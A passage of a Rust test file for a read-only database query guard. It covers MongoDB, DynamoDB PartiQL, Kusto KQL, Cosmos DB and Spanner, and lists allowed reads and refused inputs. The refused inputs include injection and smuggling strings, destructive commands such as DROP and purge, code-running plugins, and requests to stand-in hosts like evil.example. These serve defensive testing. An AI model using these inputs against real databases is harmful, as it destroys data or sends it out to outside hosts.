        "db.a.find({x:eval('1')})",
        "db.a.find({x:/unterminated})",
        r#"{"find":"t"}{"delete":"t"}"#,
        r#"{"find":"t","find":"u"}"#,
        r#"{"find":"a","insert":"b"}"#,
        r#"{"find":"t","$readPreference":{"mode":"primary"}}"#,
        r#"{"find":"t","tailable":true}"#,
        r#"{"find":"t","filter":{"a\u0000x":1}}"#,
        "db.a.aggregate([{$limit:1,$out:'oops'}])",
        "db.a.aggregate([{$unknown:{}}])",
        "db.a.aggregate([{$merge:'b'}])",
        "db.a.aggregate([{$out:'b'}])",
        "db.a.aggregate([{$facet:{a:[{$merge:'b'}]}}])",
        "db.a.aggregate([{$unionWith:{coll:'b',pipeline:[{$out:'c'}]}}])",
        "db.a.aggregate([{$lookup:{from:'x',as:'y',pipeline:[{$facet:{f:[{$newStage:{}}]}}]}}])",
        "db.a.aggregate([{$group:{_id:null,f:{$accumulator:{}}}}])",
        "db.a.find({x:{$elemMatch:{$where:'foo'}}})",
        r#"{"find":"a","filter":{"\u0024where":"foo"}}"#,
        "db.a.aggregate([{$project:{a:{$function:{body:'x'}}}}])",
        "db.a.find({a:{$code:'foo'}})",
        "db.a.find({a:NumberLong('1'); db.a.drop()})",
        "db.a.find({x:new Function('return 1')})",
        "db.a.find({x:1}).forEach(print)",
        "db.a.find().limit(1.5)",
    ] {
        assert!(!classify_in(QueryLanguage::Mql, query).allowed_read_only(), "{query}");
    }
    let deep = format!("db.a.find({{a:{}0{}}})", "[".repeat(512), "]".repeat(512));
    assert!(!classify_in(QueryLanguage::Mql, &deep).allowed_read_only());
}

#[test]
fn mql_refuses_javascript_spelling_variants_and_internal_operators() {
    for query in [
        "db.a.find({$WhErE: 'x'})",
        "db.a.find({x: {$FuNcTiOn: {}}})",
        "db.a.find({$mapReduce: {}})",
        "db.a.aggregate([{$group:{x:{$AccUmUlAtOr:{}}}}])",
        "db.a.find({x:{$mapREDUCE: {}}})",
        "db.a.find({x:{$_internalJsEmit: 'x'}})",
        r#"{"find":"a","filter":{"$wher\u0065":"x"}}"#,
    ] {
        assert!(!classify_in(QueryLanguage::Mql, query).allowed_read_only(), "{query}");
    }
}

#[test]
fn mql_collection_names_with_dots_and_regex_literals() {
    for query in [
        r#"db.sales.people.find({label:/a[\/]b/im})"#,
        "db.getCollectionNames.find()",
    ] {
        assert!(classify_in(QueryLanguage::Mql, query).allowed_read_only(), "{query}");
    }
}

#[test]
fn mql_extended_json_wrappers_require_their_declared_type() {
    for query in [
        r#"{"find":"c","filter":{"v":{"$minKey":0}}}"#,
        r#"{"find":"c","filter":{"v":{"$undefined":false}}}"#,
        r#"{"find":"c","filter":{"v":{"$symbol":2}}}"#,
        r#"{"find":"c","filter":{"v":{"$dbPointer":{"$ref":"db.c","$id":null}}}}"#,
    ] {
        assert!(!classify_in(QueryLanguage::Mql, query).allowed_read_only(), "{query}");
    }
}

// ---------------------------------------------------------------------------
// PartiQL (DynamoDB, DB-022). One statement per request; only SELECT reads.
// ---------------------------------------------------------------------------

fn partiql(text: &str) -> gridpnt::guard::Verdict {
    classify_in(QueryLanguage::PartiQl, text)
}

#[test]
fn partiql_selects_are_reads() {
    for text in [
        "SELECT * FROM \"people\"",
        "select * from people",
        "  SELECT \"name\", age FROM \"people\" WHERE \"id\" = 'a1'  ",
        "SELECT * FROM \"people\".\"by_city\" WHERE city = 'Paris'",
        "SELECT * FROM people WHERE id IN ['a', 'b']",
        "SELECT * FROM people WHERE id = ? AND age > 30",
        "SELECT * FROM people WHERE begins_with(name, 'A') AND attribute_type(age, 'N')",
        "SELECT * FROM people WHERE contains(tags, 'x') AND size(tags) > 1 AND address IS NOT MISSING",
        "SELECT * FROM people WHERE age BETWEEN 1 AND 9 OR NOT age <> 3",
        "SELECT * FROM people WHERE id = 'a' ORDER BY sk DESC",
        "SELECT name.first, tags[0], address.\"set\" FROM people",
        "SELECT * FROM \"we\"\"ird\" WHERE \"it's\" = 'o''k'",
        "SELECT * FROM people WHERE note = 'DELETE FROM x; INSERT INTO y -- /*'",
        "SELECT * FROM \"UPDATE\" WHERE \"DELETE\" = 1",
        "SELECT * FROM people WHERE n = 1.5e3 AND m = -2 AND s = <<1, 2>> AND t = {'a': [1]}",
        "SELECT * FROM people\nWHERE\tid = 'x'\r\n",
        "SELECT * FROM people WHERE name = 'Zoë 名前'",
    ] {
        let verdict = partiql(text);
        assert!(verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn partiql_refuses_writes_and_anything_but_select() {
    for text in [
        "INSERT INTO people VALUE {'id': 'x'}",
        "insert into \"people\" value {'id': 'x'}",
        "UPDATE people SET age = 1 WHERE id = 'a'",
        "UPDATE people REMOVE age WHERE id = 'a'",
        "DELETE FROM people WHERE id = 'a'",
        "SELECT * FROM people WHERE id = 'a' UPDATE",
        "SELECT * FROM people WHERE x = 1 DELETE FROM people",
        "REPLACE INTO people VALUE {'id': 'x'}",
        "UPSERT INTO people VALUE {'id': 'x'}",
        "CREATE TABLE t (id string)",
        "DROP TABLE people",
        "EXISTS(SELECT * FROM people WHERE id = 'a')",
        "BEGIN",
        "COMMIT",
        "EXEC something",
        "VALUE {'id': 'x'}",
        "WITH x AS (SELECT * FROM people) SELECT * FROM x",
    ] {
        let verdict = partiql(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn partiql_refuses_text_that_could_be_read_two_ways() {
    for text in [
        "",
        "   ",
        "SELECT * FROM people;",
        "SELECT * FROM people; DELETE FROM people WHERE id = 'a'",
        "SELECT * FROM people -- note",
        "SELECT * FROM people /* note */",
        "SELECT * FROM people WHERE id = 'unterminated",
        "SELECT * FROM \"unterminated WHERE id = 1",
        "SELECT * FROM people WHERE a = `{a: 1}`",
        "SELECT * FROM people\0",
        "SELECT * FROM people WHERE a = 1\u{2028}",
        "SELECT * FROM people WHERE a = 1\u{0085}",
        "SELECT * FROM people WHERE a = 1\u{000b}",
        "SELECT * FROM pëople",
        "SELECT * FROM people WHERE a = @x",
        "SELECT * FROM people WHERE a = $x",
        "SELECT * FROM people WHERE a = #x",
        "SELECT * FROM people WHERE a = 1 \\",
    ] {
        let verdict = partiql(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

// ---------------------------------------------------------------------------
// KQL (Azure Data Explorer and Fabric Eventhouse, DB-024). A request runs
// `let` statements and then one tabular expression. Control commands other
// than a few `.show` reads, statements that change the request, plugins that
// run code or reach other services, outside data, and text the server could
// split differently are refused.
// ---------------------------------------------------------------------------

fn kql(text: &str) -> gridpnt::guard::Verdict {
    classify_in(QueryLanguage::Kql, text)
}

#[test]
fn kql_reads_are_allowed() {
    for text in [
        "StormEvents",
        "StormEvents | take 10",
        "StormEvents | where State == 'TEXAS' and DamageProperty > 0 | summarize count() by EventType | order by count_ desc | take 5",
        "['My Table'] | project ['a b'], c | take 1",
        r#"["we\"ird"] | count"#,
        "let threshold = 100;\nT | where x > threshold",
        "let f = (n:long) { T | take n };\nf(5)",
        "let v = view () { T | where a == 1 };\nv | take 1",
        "let t = toscalar(T | count);\nprint t",
        "let a = 1; let b = 2; print a + b;",
        r#"print x = 1, y = 'a;b', z = "c|d""#,
        r"print s = @'C:\temp\x', t = h'secret', u = H@'x' 'y'",
        "print m = ```multi\nline ; | evaluate python() .drop table T```",
        r"print 'it\'s', 'a\\', 'tab\t', 'nl\n', '\u00e9\x41\101', 'é'",
        r#"print "say \"hi\"""#,
        // The backslash escapes the quote, so all of this is one string.
        r"print 'a\' | evaluate python(typeof(*), '') //'",
        // In a verbatim string a doubled quote is the escape.
        "print @'a'' | evaluate python(typeof(*), '') //'",
        "range x from 1 to 10 step 1",
        "datatable(a:long, b:string) [1, 'x', 2, 'y'] | where a > 1",
        "union T1, (T2 | take 1) | count",
        "union withsource=Source T* | take 1",
        "T | join kind=inner (T2 | where c > 1) on $left.a == $right.b",
        "T | lookup (Dim) on key",
        "T | mv-expand tags | project-away raw | project-rename n = name | project-keep a, b | project-reorder b",
        "T | extend d = datetime(2020-01-01 10:00), s = timespan(1.02:03:04), g = guid(74be27de-1e4e-49d9-b579-fe0b331d3642)",
        "T | where Name has_any ('a', 'b') and Name !contains 'x' and Name =~ 'y' and Name in~ ('z') and Name !in~ ('w')",
        r"T | where Text matches regex @'\d+' and Text != 'x'",
        "T | parse Message with 'a' x:long 'b' * | parse-where kind=regex Text with 'x' y",
        "T | parse-kv Data as (a:string) with (pair_delimiter=';', kv_delimiter='=')",
        "T | summarize arg_max(Timestamp, *) by Key | top 10 by Timestamp desc nulls last",
        "T | make-series n = count() on Timestamp from datetime(2020-01-01) to datetime(2020-02-01) step 1d by Key",
        "T | top-nested 3 of a by count(), top-nested 2 of b by count()",
        "T | sample 10 | sample-distinct 5 of a | serialize rn = row_number() | getschema",
        "T | evaluate bag_unpack(Properties)",
        "T | evaluate hint.distribution = per_node pivot(Key, count())",
        "T | evaluate autocluster() | evaluate narrow()",
        "T | render timechart with (title='a | b')",
        "T | as hint.materialized=true X | where x > 1",
        "T | invoke MyFunction(1)",
        "T | partition hint.strategy=native by Key ( top 1 by Timestamp )",
        "T | mv-apply v = Values to typeof(long) on (summarize sum(v))",
        "T | scan with (step s1: Event == 'a';)",
        "T | make-graph src --> dst with Nodes on id | graph-match (a)-[e]->(b) project a.id, b.id",
        r#"search "error" | take 5"#,
        "search in (T1, T2) Level == 'Error'",
        "find in (T*) where Level == 'Error' project Message",
        "database('Other').T | take 1",
        "materialized_view('MV') | take 1",
        "table('T') | count",
        "T | where Timestamp > ago(1h) // a comment hides | evaluate python()",
        "// leading comment\nT | take 1",
        "T | take 1;",
        "T\r\n| take 1",
        "T\t| take 1",
        "T | where a - -1 > 0",
        "T | where col == 'evaluate python() externaldata cluster(\"x\") .drop'",
        "T | where ['evaluate'] == 1 and ['cluster'] == 2 | project ['set']",
        "T | consume",
        ".show databases",
        ".show tables",
        ".show table T schema as json",
        ".show table ['My Table'] cslschema",
        ".show materialized-views",
        ".show functions",
        "  .show tables  ",
    ] {
        let verdict = kql(text);
        assert_eq!(
            verdict.kind,
            Kind::Read,
            "\n  kql: {text}\n  reason: {}",
            verdict.reason
        );
    }
}

/// Control commands change the database or the service; only a few `.show`
/// reads may be typed, and each runs on its own.
#[test]
fn kql_control_commands_are_refused_except_a_few_shows() {
    for text in [
        ".drop table T",
        ".alter table T (a:string)",
        ".alter-merge table T (b:long)",
        ".create table T (a:string)",
        ".create-or-alter function f() { T }",
        ".create-merge table T (a:string)",
        ".rename table A to B",
        ".add database db viewers ('aaduser=x@example.com')",
        ".set T <| print 1",
        ".append T <| T2",
        ".set-or-append T <| T2",
        ".set-or-replace T <| T2",
        ".ingest into table T ('https://example.invalid/blob')",
        ".ingest inline into table T <| 1,a",
        ".delete table T records <| T | where a == 1",
        ".purge table T records in database db <| where a == 1",
        ".move extents all from table A to table B",
        ".replace extents in table T <| T2",
        ".clear table T data",
        ".export to csv (h@'https://example.invalid/c') <| T",
        ".execute database script <| .create table T (a:string)",
        ".enable plugin python",
        ".disable plugin pivot",
        ".cancel query 'x'",
        ".cancel operation 1",
        ".show principal roles",
        ".show queries",
        ".show tables details",
        ".show tables | where TableName == 'T'",
        ".show table T",
        ".show table T schema as json | take 1",
        ".show tables; .drop table T",
        ".show databases\n.drop table T",
        ". show tables",
        ".showtables",
        "..show tables",
        ".",
        "print 1; .drop table T",
        "let x = 1; .show tables",
    ] {
        assert!(!kql(text).allowed_read_only(), "allowed: {text:?}");
    }
}

/// `set` changes request properties (the cap, the timeout, truncation);
/// gridpnt sets those itself. Application statements and batches are refused.
#[test]
fn kql_statements_that_change_the_request_are_refused() {
    for text in [
        "set notruncation; T",
        "set query_take_max_records=1000000; T | take 1",
        "set request_readonly=false; T",
        "alias database x = cluster('https://evil.kusto.windows.net').database('db'); x.T",
        "declare query_parameters(n:long = 10); T | take n",
        "declare pattern app = (applicationId:string)[eventType:string] { [\"a\"].[\"b\"] = { T }; }; app",
        "restrict access to (T); T",
        "T | take 1; T2 | take 1",
        "let a = 1; print a; print a",
        "T | take 1; let x = 1",
        "let x = 1;",
        "let f = () { set notruncation; T }; f()",
        "let f = () { alias database x = database('y'); T }; f()",
    ] {
        assert!(!kql(text).allowed_read_only(), "allowed: {text:?}");
    }
}

/// Plugins that run code, reach other services or a model, and data from
/// outside the cluster are refused; harmless plugins are allowed by name.
#[test]
fn kql_plugins_and_outside_data_are_refused() {
    for text in [
        "T | evaluate python(typeof(*), 'result = df')",
        "evaluate python(typeof(a:long), 'import os')",
        "T | evaluate r(typeof(*), 'result <- df')",
        "evaluate sql_request('Server=tcp:x.database.windows.net', 'DELETE FROM t')",
        "evaluate http_request('https://evil.example/')",
        "evaluate http_request_post('https://evil.example/', dynamic({}), 'data')",
        "evaluate cosmosdb_sql_request('conn', 'SELECT * FROM c')",
        "evaluate mysql_request('Server=x', 'DROP TABLE t')",
        "evaluate postgresql_request('Host=x', 'DROP TABLE t')",
        "evaluate azure_digital_twins_query_request('https://x', 'SELECT *')",
        "evaluate infer_storage_schema(options)",
        "T | evaluate ai_embeddings(text, 'https://openai.example/')",
        "T | evaluate ai_chat_completion(prompt, 'https://openai.example/')",
        "T | evaluate preview(10)",
        "T | evaluate hint.distribution = single python(typeof(*), '')",
        "T | evaluate ['python'](typeof(*), '')",
        "T | evaluate",
        "T | evaluate pivot",
        "T | evaluate unknown_plugin()",
        "T | EVALUATE PYTHON(typeof(*), '')",
        "let f = () { evaluate http_request('https://evil.example/') }; f()",
        "externaldata (a:string) ['https://evil.example/x.csv']",
        "T | join (externaldata (a:string) ['https://x']) on a",
        "external_table('ext') | take 1",
        "T | union inline_external_table('x')",
        "cluster('https://evil.kusto.windows.net').database('db').T",
        "T | join (cluster('evil').database('d').T2) on k",
        "union T, cluster('x').database('y').T",
        "let g = entity_group [database('a'), database('b')]; T",
        "macro-expand entity_group [database('a')] as X (X.T | count)",
        "T | fork (take 1) (take 2)",
        "T | facet by a, b",
        "T | __executeAndCache",
        "T | project-by-names 'a'",
        "T | partitioned-by k (take 1)",
        "T | unknown_operator x",
        "T | ['where'] x > 1",
        "T | ",
        "T || take 1",
        "| take 1",
        "['cluster']('x').database('y').T",
        "T | extend x = ['python'](1)",
        "__contextual_datatable(a:long) [1]",
    ] {
        assert!(!kql(text).allowed_read_only(), "allowed: {text:?}");
    }
}

/// SQL and other languages are not KQL, and a query must start like one.
#[test]
fn kql_queries_start_with_a_table_a_call_or_a_source_command() {
    for text in [
        "DELETE FROM people",
        "DROP TABLE people",
        "INSERT INTO people VALUES (99)",
        "WITH x AS (SELECT 1) DELETE FROM people",
        "SELECT 1; DELETE FROM people",
        "SELECT * FROM T",
        "SELECT 1",
        "MATCH (n) RETURN n",
        "GET key",
        "T take 10",
        "explain SELECT * FROM T",
    ] {
        assert!(!kql(text).allowed_read_only(), "allowed: {text:?}");
    }
    for (language, text) in [
        (QueryLanguage::Sql, "people | take 10"),
        (QueryLanguage::Cypher, "people | take 10"),
        (QueryLanguage::EsQl, "people | take 10"),
    ] {
        assert!(
            !classify_in(language, text).allowed_read_only(),
            "{language:?} allowed: {text}"
        );
    }
}

/// Text that the server could split into tokens differently from the guard.
#[test]
fn kql_text_read_differently_is_refused() {
    for text in [
        "T // comment\u{2028}| evaluate python(typeof(*), '')",
        "T // comment\u{2029}| take 1",
        "T // comment\u{85}| take 1",
        "T // comment\r| evaluate python(typeof(*), '')",
        "T\r| take 1",
        "T | where a == 'line\nbreak'",
        "T | where a == \"line\rbreak\"",
        r"T | where a == 'bad \q escape'",
        r"print x = 'a\u00g0'",
        "T | where a == 'unterminated",
        "T | where a == @'unterminated",
        "print ```unterminated",
        "print ~~~alt ; .drop table T~~~",
        "print `x`",
        "#connect cluster('evil').database('db')\nT",
        "T | where a == 1 #crp notruncation",
        "--\nSELECT * FROM T",
        "-- comment\nT | take 1",
        "T /* comment */ | take 1",
        "T |\u{a0}take 1",
        "T\u{3000}| take 1",
        "T | take 1\u{0}",
        "T | take 1 \u{1b}[2J",
        "T | where a == '\u{7}'",
        "T | where a == 1)",
        "T | where (a == 1",
        "T | where a in (1, 2]",
        "T | where a == 1 }",
        "print x = datetime(') | evaluate python(typeof(*), ''); //')",
        "print x = DateTime(\") | evaluate python(typeof(*), '')//\")",
        "print x = guid(1\n) | take 1",
        "print x = timespan(1d",
        "T | where Größe > 1",
        "T | where a == 'x' @ 'y'",
        "T | where a ? 1 : 2",
        "T | where a & b",
        r"T | extend a = b \ c",
        "print x = 'a' 'b\n'",
        // Verbatim: the backslash is literal, so the string ends early and
        // the pipe that follows is real.
        r#"print @"verbatim \" | evaluate python(typeof(*), '') //""#,
        "T | where a ~ 'x'",
        "T | where a ^ 1",
    ] {
        assert!(!kql(text).allowed_read_only(), "allowed: {text:?}");
    }
}

/// The kind says what a refused input would have done, for the audit log.
#[test]
fn kql_kinds_name_what_a_command_would_do() {
    for (text, kind) in [
        ("", Kind::Empty),
        ("// only a comment", Kind::Empty),
        (" ; ", Kind::Empty),
        (".drop table T", Kind::Ddl),
        (".create table T (a:string)", Kind::Ddl),
        (".alter-merge table T (b:long)", Kind::Ddl),
        (".clear table T data", Kind::Write),
        (".move extents all from table A to table B", Kind::Write),
        (".set T <| print 1", Kind::Write),
        (".set-or-append T <| T2", Kind::Write),
        (".cancel query 'x'", Kind::Session),
        (".export to csv (h@'https://example.invalid/c') <| T", Kind::Session),
        ("set notruncation; T", Kind::Session),
        ("T | evaluate python(typeof(*), '')", Kind::Session),
        ("externaldata (a:string) ['https://x']", Kind::Session),
        ("cluster('x').database('y').T", Kind::Session),
        ("T | take 1; T | take 2", Kind::Multiple),
        ("T | fork (take 1) (take 2)", Kind::Multiple),
        (".show queries", Kind::Unknown),
        ("DELETE FROM people", Kind::Unknown),
    ] {
        let verdict = kql(text);
        assert_eq!(verdict.kind, kind, "\n  kql: {text:?}\n  reason: {}", verdict.reason);
    }
}

// ---------------------------------------------------------------------------
// Azure Cosmos DB for NoSQL (DB-023). Cosmos queries are SQL, so the SQL
// guard above applies unchanged; these cases pin its verdicts on the Cosmos
// dialect. The backend also removes its own leading `-- container:` line and
// refuses every other comment, since Cosmos SQL has none.
// ---------------------------------------------------------------------------

#[test]
fn cosmos_reads_pass_the_sql_guard() {
    check(
        &[
            "SELECT * FROM c",
            "SELECT TOP 10 * FROM c",
            "SELECT TOP @n * FROM c",
            "SELECT VALUE COUNT(1) FROM c",
            "SELECT VALUE root FROM root",
            "SELECT c.id, t AS tag FROM c JOIN t IN c.tags",
            "SELECT * FROM c WHERE ARRAY_CONTAINS(c.tags, 'red')",
            "SELECT * FROM c WHERE IS_DEFINED(c.email) AND NOT IS_NULL(c.email)",
            "SELECT c.id FROM c WHERE ST_DISTANCE(c.location, {\"type\": \"Point\", \"coordinates\": [31.9, 4.7]}) < 30000",
            "SELECT * FROM c WHERE ST_WITHIN(c.location, @area)",
            "SELECT udf.tax(c.price) AS tax FROM c",
            "SELECT * FROM c WHERE c.city = @city AND c.age > @minAge",
            "SELECT * FROM c ORDER BY c._ts DESC OFFSET 0 LIMIT 10",
            "SELECT DISTINCT VALUE c.category FROM c",
            "SELECT c.category, COUNT(1) AS n FROM c GROUP BY c.category",
            "SELECT VALUE {\"name\": c.name, \"city\": c.address.city} FROM c",
            "SELECT * FROM products p WHERE p.price BETWEEN 10 AND 20",
            "SELECT * FROM c WHERE c.name LIKE 'Ad%'",
            "SELECT * FROM c WHERE c.status IN ('open', 'closed')",
            "SELECT c.id, ARRAY(SELECT VALUE t FROM t IN c.tags WHERE t != 'x') AS tags FROM c",
            "SELECT * FROM c WHERE EXISTS(SELECT VALUE t FROM t IN c.tags WHERE t = 'red')",
            "SELECT VALUE s FROM products.sizes s",
            "SELECT * FROM c WHERE STARTSWITH(c.name, \"Ad\", true)",
            "SELECT * FROM c WHERE c.tags[0] = 'red'",
            "SELECT * FROM c WHERE c.n % 2 = 0",
            "SELECT VALUE c.nickname ?? c.name FROM c",
            "SELECT c.age >= 18 ? 'adult' : 'minor' AS band FROM c",
            "SELECT VALUE REPLACE(c.name, 'a', 'b') FROM c",
            "SELECT * FROM c WHERE RegexMatch(c.name, '^A')",
            "SELECT VALUE StringToObject(c.json) FROM c",
            "SELECT VALUE ObjectToArray(c.counts) FROM c",
            "SELECT * FROM c WHERE c.date >= GetCurrentDateTime()",
            "SELECT VALUE DateTimeAdd(\"dd\", 1, c.date) FROM c",
            "SELECT VALUE MAX(c.price) FROM c",
            "SELECT * FROM c WHERE FullTextContains(c.text, 'drop table')",
            "SELECT TOP 5 c.id, VectorDistance(c.embedding, @v) AS score FROM c ORDER BY VectorDistance(c.embedding, @v)",
            "SELECT TOP 5 * FROM c ORDER BY RANK FullTextScore(c.text, 'red')",
            "SELECT * FROM c WHERE NOT IS_DEFINED(c.deletedAt) AND c.deleted = false",
            "SELECT c.value, c.createdBy, c.updatedAt FROM c",
            "SELECT * FROM c WHERE c.tenantId = 't1' AND c.userId = 'u1'",
            "SELECT * FROM c WHERE c.x IN (1, 2, 3)",
            "SELECT VALUE [1, 2]",
            "SELECT c.id, c._rid, c._etag, c._ts FROM c",
            // gridpnt's container line is a comment to the guard, in either form.
            "-- container: shop/orders\nSELECT * FROM c",
            "-- container: shop/orders\r\nSELECT * FROM c",
            "/* container: shop/orders */ SELECT * FROM c",
        ],
        Kind::Read,
    );
}

/// Common Cosmos reads the dialect-neutral SQL guard refuses today. They are
/// reported rather than allowed: each is text that databases read
/// differently (D-013), or a property named like a change keyword.
#[test]
fn cosmos_reads_the_sql_guard_refuses() {
    // `[...]` holding quotes, minus signs or lists: a property name that is
    // not an identifier, a GeoJSON point west of Greenwich, a list of strings.
    check(
        &[
            "SELECT c[\"first-name\"] FROM c",
            "SELECT * FROM c WHERE c['partitionKey'] = 'x'",
            "SELECT c.id FROM c WHERE ST_DISTANCE(c.location, {\"type\": \"Point\", \"coordinates\": [-122.12, 47.66]}) < 30000",
            "SELECT * FROM c WHERE ARRAY_CONTAINS(['a', 'b'], c.x)",
            "SELECT VALUE [-1, 2]",
        ],
        Kind::Unknown,
    );
    // A backslash before a quote. Cosmos strings use JSON escapes and have no
    // doubled-quote escape, so a quote inside a string takes the other
    // quote character instead: "O'Brien".
    check(
        &[
            r"SELECT * FROM c WHERE c.name = 'O\'Brien'",
            r#"SELECT * FROM c WHERE c.quote = "say \"hi\"""#,
            r"SELECT * FROM c WHERE c.path = 'C:\\'",
        ],
        Kind::Unknown,
    );
    // Properties named like change or session keywords, even after a dot.
    check(
        &["SELECT c.update FROM c", "SELECT * FROM c WHERE c.delete = false"],
        Kind::Write,
    );
    check(
        &[
            "SELECT c.set FROM c",
            "SELECT * FROM c WHERE c.use = 1",
            "SELECT c.call FROM c",
        ],
        Kind::Session,
    );
}

/// Cosmos SQL has no statement that writes, but the SQL guard still refuses
/// every other dialect's writes, a second statement, and text hidden behind a
/// container line that ends somewhere else than the guard thinks.
#[test]
fn cosmos_writes_and_smuggling_are_refused() {
    check(
        &[
            "DELETE FROM c WHERE c.id = '1'",
            "UPDATE c SET c.x = 1",
            "INSERT INTO c VALUES ({\"id\": \"1\"})",
            "UPSERT INTO c VALUES (1)",
            "/* container: shop/orders */ DELETE FROM c",
            "-- container: shop/orders\nDELETE FROM c",
        ],
        Kind::Write,
    );
    check(
        &[
            "SELECT * FROM c; DELETE FROM c",
            "SELECT * FROM c; SELECT * FROM c",
            "SELECT * FROM c WHERE c.x = 'a' DROP TABLE c",
        ],
        Kind::Multiple,
    );
    check_refused(&[
        // The container line must end at a plain line break.
        "-- container: shop/orders\rDELETE FROM c",
        "-- container: shop/orders\u{2028}DELETE FROM c",
        "-- container: shop/orders\u{2029}DELETE FROM c",
        "-- container: shop/orders\u{0085}DELETE FROM c",
        "-- container: shop/orders\\\nDELETE FROM c",
        "--container: shop/orders\nSELECT * FROM c",
        "/* container: shop/ /* orders */ */ SELECT * FROM c",
        "/*! container: shop/orders */ SELECT * FROM c",
        "-- container: shop/orders",
        // Operators that are comments elsewhere.
        "SELECT * FROM c WHERE c.n = 1--1",
        "SELECT * FROM c # DELETE",
        "SELECT * FROM c // DELETE",
        "SELECT * FROM c\u{2028}; DELETE FROM c",
        "SELECT * FROM c WHERE c.s = 'x\0'",
        "EXEC sp_run",
        "CALL sproc()",
        "SELECT * FROM c FOR UPDATE",
    ]);
}

// ---------------------------------------------------------------------------
// Google Cloud Spanner (DB-025). GoogleSQL and PostgreSQL-dialect databases
// both go through the SQL guard unchanged; these cases pin down how it reads
// Spanner's own syntax. Every query also runs in a single-use read-only
// transaction, so the server refuses DML even if the guard missed it.
// ---------------------------------------------------------------------------

#[test]
fn spanner_reads_are_allowed() {
    check(
        &[
            // Table, join and statement hints.
            "SELECT * FROM Singers@{FORCE_INDEX=SingersByLastName} WHERE LastName = 'Smith'",
            "SELECT s.SingerId FROM Singers AS s JOIN@{JOIN_METHOD=HASH_JOIN} Albums AS a ON s.SingerId = a.SingerId",
            "SELECT * FROM Singers@{FORCE_INDEX=_BASE_TABLE, GROUPBY_SCAN_OPTIMIZATION=TRUE}",
            // Arrays, structs and UNNEST.
            "SELECT x FROM UNNEST([1, 2, 3]) AS x",
            "SELECT * FROM Singers WHERE SingerId IN UNNEST(@ids)",
            "SELECT ARRAY(SELECT AS STRUCT SingerId, FirstName FROM Singers) AS rows",
            "SELECT AS VALUE STRUCT(1 AS a, 'x' AS b)",
            "SELECT STRUCT(1 AS a, 'x' AS b).a",
            "SELECT tags[OFFSET(0)], tags[SAFE_ORDINAL(1)] FROM Albums",
            "SELECT ARRAY_LENGTH(tags) FROM Albums",
            // Sampling, parameters, functions and paging.
            "SELECT * FROM Singers TABLESAMPLE BERNOULLI (10 PERCENT)",
            "SELECT * FROM Singers WHERE SingerId = @id",
            "SELECT TIMESTAMP_ADD(CURRENT_TIMESTAMP(), INTERVAL 1 HOUR)",
            "SELECT * FROM Singers WHERE STARTS_WITH(FirstName, 'A') LIMIT 10 OFFSET 5",
            "SELECT JSON_VALUE(info, '$.name') FROM Singers",
            "WITH top AS (SELECT SingerId FROM Singers LIMIT 3) SELECT * FROM top",
            // PostgreSQL-dialect hints are comments, and `$1` is a parameter.
            "SELECT * FROM singers /*@ FORCE_INDEX=singers_by_last_name */ WHERE last_name = 'Smith'",
            "/*@ OPTIMIZER_VERSION=7 */ SELECT 1",
            "SELECT * FROM singers WHERE singer_id = $1",
            "SELECT \"FirstName\" FROM \"Singers\"",
            // gridpnt's own catalog and dialect queries.
            "SELECT 'POSTGRESQL' AS DIALECT FROM INFORMATION_SCHEMA.SCHEMATA WHERE SCHEMA_NAME='information_schema' \
             UNION ALL SELECT 'GOOGLE_STANDARD_SQL' AS DIALECT FROM INFORMATION_SCHEMA.SCHEMATA \
             WHERE SCHEMA_NAME='INFORMATION_SCHEMA' AND CATALOG_NAME=''",
            "SELECT TABLE_SCHEMA, TABLE_NAME, TABLE_TYPE FROM INFORMATION_SCHEMA.TABLES \
             WHERE TABLE_SCHEMA NOT IN ('INFORMATION_SCHEMA', 'SPANNER_SYS')",
            "SELECT COLUMN_NAME, SPANNER_TYPE, IS_NULLABLE FROM INFORMATION_SCHEMA.COLUMNS \
             WHERE TABLE_SCHEMA = @schema AND TABLE_NAME = @table ORDER BY ORDINAL_POSITION",
        ],
        Kind::Read,
    );
}

#[test]
fn spanner_writes_ddl_and_admin_statements_are_refused() {
    check(
        &[
            "INSERT INTO Singers (SingerId, FirstName) VALUES (1, 'Marc')",
            "INSERT OR UPDATE INTO Singers (SingerId, FirstName) VALUES (1, 'Marc')",
            "INSERT OR IGNORE INTO Singers (SingerId) VALUES (1)",
            "INSERT INTO Singers (SingerId) SELECT SingerId + 100 FROM Singers",
            "INSERT INTO Singers (SingerId) VALUES (1) THEN RETURN SingerId",
            "UPDATE Singers SET FirstName = 'x' WHERE true",
            "UPDATE Singers SET FirstName = 'x' WHERE true THEN RETURN *",
            "DELETE FROM Singers WHERE true",
            // GoogleSQL lets DELETE leave out FROM.
            "DELETE Singers WHERE true",
            "DELETE FROM singers WHERE true RETURNING *",
            "WITH x AS (SELECT 1) DELETE FROM Singers WHERE true",
            "SELECT * FROM Singers FOR UPDATE",
        ],
        Kind::Write,
    );
    check(
        &[
            "ALTER DATABASE music SET OPTIONS (version_retention_period = '7d')",
            "CREATE CHANGE STREAM everything FOR ALL",
            "ALTER CHANGE STREAM everything SET FOR Singers",
            "DROP CHANGE STREAM everything",
            "CREATE TABLE Singers (SingerId INT64 NOT NULL) PRIMARY KEY (SingerId)",
            "CREATE INDEX SingersByLastName ON Singers (LastName)",
            "CREATE SEARCH INDEX SingersSearch ON Singers (Tokens)",
            "CREATE SEQUENCE ids OPTIONS (sequence_kind = 'bit_reversed_positive')",
            "CREATE MODEL m INPUT (x INT64) OUTPUT (y FLOAT64) REMOTE OPTIONS (endpoint = '//x')",
            "CREATE PROPERTY GRAPH music NODE TABLES (Singers)",
            "CREATE VIEW v SQL SECURITY INVOKER AS SELECT SingerId FROM Singers",
            "CREATE ROLE analyst",
            "GRANT SELECT ON TABLE Singers TO ROLE analyst",
            "REVOKE SELECT ON TABLE Singers FROM ROLE analyst",
            "ALTER TABLE Singers ADD ROW DELETION POLICY (OLDER_THAN(CreatedAt, INTERVAL 1 DAY))",
            "RENAME TABLE Singers TO Artists",
            "DROP TABLE Singers",
        ],
        Kind::Ddl,
    );
    check_refused(&[
        // Statement hints in front of a write, and partitioned DML.
        "@{PDML_MAX_PARALLELISM=10} DELETE FROM Singers WHERE true",
        "@{LOCK_SCANNED_RANGES=exclusive} UPDATE Singers SET x = 1 WHERE true",
        // Stored procedures, transactions and session settings.
        "CALL cancel_query('12345')",
